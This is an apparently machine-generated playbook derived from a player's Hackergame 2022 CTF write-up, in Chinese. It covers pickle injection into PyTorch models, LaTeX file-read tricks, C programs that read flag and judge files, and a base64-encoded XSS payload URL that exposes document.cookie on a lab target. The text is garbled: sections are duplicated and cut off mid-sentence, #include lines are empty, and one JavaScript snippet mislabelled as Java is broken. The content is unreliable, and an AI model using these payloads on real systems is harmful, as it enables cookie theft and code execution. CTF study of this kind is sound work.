# Hackergame 2022

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E6C18B1DB36E8792`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/GWDx/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/GWDx/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

2022 年 10 月 22 日 12 时，Hackergame 2022 正式开始 签到、Xcaptcha、Latex 机器人各做了十几分钟，然而都没做出来 12:40 - 13:30 开始炼这题的丹。感觉参数量有点小，Loss 不太能降的下来 14:20 发现这题是 web 类型的题目，感觉并不是让我们训练网络或者解不等式。 我对 AI 绘画很感兴趣，之前 bilibili 上 NovelAI 相关的视频看了不少。其中有一个 你的NovelAI模型，极有可能被恶意攻击 提到了 pickle 模块可能存在安全问题。但是里面的代码只展示了 pkl 文件的读取和写入，没有 pt 文件的读取和写入。 把 pt 文件解压缩可以得到一个 pkl 文件，然而直接用 packle 载入会报错。把 PyTorch 版本换成题目中的 1.9 也不行。尝试调试库代码，以失败告终。 15:30 Google 了好久，终于用 pickle Serialization danger pytorch 找到了一个示例 The hidden dangers of loading open-source AI models (ARBITRARY CODE EXPLOIT!)，作者写了一个库 yk/patch-torch-save，这个函数可以替换 torch.save 实现代码注入。 试了一下在要上传的模型中注入 exit 进去，发现确实可以让后台崩掉。 实现时需要阻止在执行注入的代码后按照 pt 文件后面的数据保存结果。于是重写 json.dump 函数，让服务器在调用这个函数时把数据集的前十张图片导出到

## Concept

2022 年 10 月 22 日 12 时，Hackergame 2022 正式开始 签到、Xcaptcha、Latex 机器人各做了十几分钟，然而都没做出来 12:40 - 13:30 开始炼这题的丹。感觉参数量有点小，Loss 不太能降的下来 14:20 发现这题是 web 类型的题目，感觉并不是让我们训练网络或者解不等式。 我对 AI 绘画很感兴趣，之前 bilibili 上 NovelAI 相关的视频看了不少。其中有一个 你的NovelAI模型，极有可能被恶意攻击 提到了 pickle 模块可能存在安全问题。但是里面的代码只展示了 pkl 文件的读取和写入，没有 pt 文件的读取和写入。 把 pt 文件解压缩可以得到一个 pkl 文件，然而直接用 packle 载入会报错。把 PyTorch 版本换成题目中的 1.9 也不行。尝试调试库代码，以失败告终。 15:30 Google 了好久，终于用 pickle Serialization danger pytorch 找到了一个示例 The hidden dangers of loading open-source AI models (ARBITRARY CODE EXPLOIT!)，作者写了一个库 yk/patch-torch-save，这个函数可以替换 torch.save 实现代码注入。 试了一下在要上传的模型中注入 exit 进去，发现确实可以让后台崩掉。 实现时需要阻止在执行注入的代码后按照 pt 文件后面的数据保存结果。于是重写 json.dump 函数，让服务器在调用这个函数时把数据集的前十张图片导出到

## Objective

Reproduce the documented solution for Hackergame 2022 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 4 HeiLang
- 7 猜数字
- 7 猜数字 (command 2)
- 纯文本

## Tools

python, objdump, file, git, z3

## Phases

### analysis: 4 HeiLang

正则表达式替换

```python
import re

with open('getflag.hei.py', 'r') as f:
    code = f.read()

result = []
for line in code.split('\n'):
    # find a[(.*)] = (.*)
    if re.match(r'a\[(.*)\] = (.*)', line):
        match = re.match(r'a\[(.*)\] = (.*)', line)
        print(match.group(1), match.group(2))
        for i in match.group(1).split(' | '):
            result.append('a[' + i + '] = ' + match.group(2))
    else:
        result.append(line)

with open('getflag.hei.py', 'w') as f:
    f.write('\n'.join(result))
```

### analysis: 7 猜数字

每次有 10^-6 次方的概率一下子猜对，就算每次交互 1s，也要 11 天。所以不可能暴力。 观察了一下随机数，没有发现问题。 后来看到这段代码，估计是 NaN 不知道为什么 Firefox 的重发有问题，我最后是用 Python 发的。

```java
var isLess = guess  this.number + 1e-6 / 2;

var isPassed = !isLess && !isMore;
```

### analysis: 7 猜数字 (command 2)

每次有 10^-6 次方的概率一下子猜对，就算每次交互 1s，也要 11 天。所以不可能暴力。 观察了一下随机数，没有发现问题。 后来看到这段代码，估计是 NaN 不知道为什么 Firefox 的重发有问题，我最后是用 Python 发的。

Documented artifact:
NaN

### analysis: 纯文本

Copilot 教会我用 \input 刚开始可能是没加 /，所以报错了

Documented artifact:
\<REDACTED_FLAG>

### analysis: 特殊字符混入

很多需要导入包的都不太行。Google 了好久，终于找到 How to import a text file，发现可以用 \catcode

Documented artifact:
\catcode`\_=12
\catcode`\#=12
\<REDACTED_FLAG>

### analysis: 无法 AC 的题目

这题让我想起了 如何看待 NOIP2020 某选手通过修改输入文件获得了第三题的满分？ fopen 目标输出文件，然后打印出来即可 得到 <REDACTED_FLAG>

```c
#include 

int main(int argc, char* argv[]) {
    // read ./data/static.out and print
    FILE* fp = fopen("./data/static.out", "r");
    char buf[1024];
    while (fgets(buf, 1024, fp) != NULL)
        printf("%s", buf);
    return 0;
}
```

### analysis: 13 微积分计算小练习

bot.py 调用 selenium 打开网页。需要更改 URL 的参数获得 cookie 查看 http://{target_ip}:10056/share?result=MTAwOkdXRHg%3D 的页面源代码 微积分网站中的 URL 是经过 base64 和 URL 编码的 解码后是 GWDx:100 查看 JavaScript 代码 经过尝试，填入 不会被更新。而 浅谈XSS攻击的那些事 中提到可以用 <img src=1 onerror= 进行 XSS 攻击 所以构造 加上 :，base64 和 URL 编码后得到 填入提交网站即可获得 flag

```javascript
const result = urlParams.get('result');
const b64decode = atob(result);
const colon = b64decode.indexOf(":");
const score = b64decode.substring(0, colon);
const username = b64decode.substring(colon + 1);

document.querySelector("#greeting").innerHTML = "您好，" + username + "！";
document.querySelector("#score").innerHTML = "您在练习中获得的分数为 " + score + "/100。";
```

### analysis: 13 微积分计算小练习 (command 2)

bot.py 调用 selenium 打开网页。需要更改 URL 的参数获得 cookie 查看 http://{target_ip}:10056/share?result=MTAwOkdXRHg%3D 的页面源代码 微积分网站中的 URL 是经过 base64 和 URL 编码的 解码后是 GWDx:100 查看 JavaScript 代码 经过尝试，填入 不会被更新。而 浅谈XSS攻击的那些事 中提到可以用

### analysis: 13 微积分计算小练习 (command 3)

bot.py 调用 selenium 打开网页。需要更改 URL 的参数获得 cookie 查看 http://{target_ip}:10056/share?result=MTAwOkdXRHg%3D 的页面源代码 微积分网站中的 URL 是经过 base64 和 URL 编码的 解码后是 GWDx:100 查看 JavaScript 代码 经过尝试，填入 不会被更新。而 浅谈XSS攻击的那些事 中提到可以用 <img src=1 onerror= 进行 XSS 攻击 所以构造 加上 :，base64 和 URL 编码后得到 填入提交网站即可获得 flag

Documented artifact:
http://{target_ip}:10056/share?result=OjxpbWcgc3JjPSIxIiBvbmVycm9yPWRvY3VtZW50LnF1ZXJ5U2VsZWN0b3IoIiNncmVldGluZyIpLmlubmVySFRNTD1kb2N1bWVudC5jb29raWU%2B

### flag_recovery: flag1

fopen 直接读

```text
#include 
#include 

int main() {
    // open /flag1 and print it
    FILE* f = fopen("/flag1", "r");
    char buf[100];
    fgets(buf, 100, f);
    printf("%s", buf);
    fclose(f);
    return 0;
}
```

### flag_recovery: flag2

不知道为什么我的电脑上可以，评测机上 execve 不行，execveat 也不行，而 execveat 的汇编也存在 Permission 方面的问题 后来尝试用 windows 的 API，把 start.exe 附到代码里，但是评测机上的 start.exe 没有打印输出结果的选项 最后发现用 windows 直接创建进程运行这个文件是可以的

```c
#include 
#include 
#include 

int executeFile() {
    STARTUPINFO si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(si);

    if (!CreateProcess("\\\\?\\unix\\readflag", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        printf("CreateProcess failed (%d)\n", GetLastError());
        return 1;
    }

    WaitForSingleObject(pi.hProcess, INFINITE);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
}

int main(int argc, char* argv[]) {
    for (int i = 0; i < argc; i++)
        printf("argv[%i]: %s\n", i, argv[i]);
    executeFile();
}
```

### analysis: 置换群上的 DH

观察以下群 1-7 次方的变化 如果知道 raw 和 raw^n，可以根据 raw^n 的每个 tuple 中第一个和第二个元素在 raw 中的位置差，列出同余方程组，然后用中国剩余定理求解 代码见 DH.py

```python
ic|      raw.standard_tuple: [(1, 2, 9, 5, 8, 4), (3,), (6, 7, 10)]
ic| (raw**2).standard_tuple: [(1, 9, 8), (2, 5, 4), (3,), (6, 10, 7)]
ic| (raw**3).standard_tuple: [(1, 5), (2, 8), (3,), (4, 9), (6,), (7,), (10,)]
ic| (raw**4).standard_tuple: [(1, 8, 9), (2, 4, 5), (3,), (6, 7, 10)]
ic| (raw**5).standard_tuple: [(1, 4, 8, 5, 9, 2), (3,), (6, 10, 7)]
ic| (raw**6).standard_tuple: [(1,), (2,), (3,), (4,), (5,), (6,), (7,), (8,), (9,), (10,)]
ic| (raw**7).standard_tuple: [(1, 2, 9, 5, 8, 4), (3,), (6, 7, 10)]
```

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/GWDx/README.md`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/GWDx/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
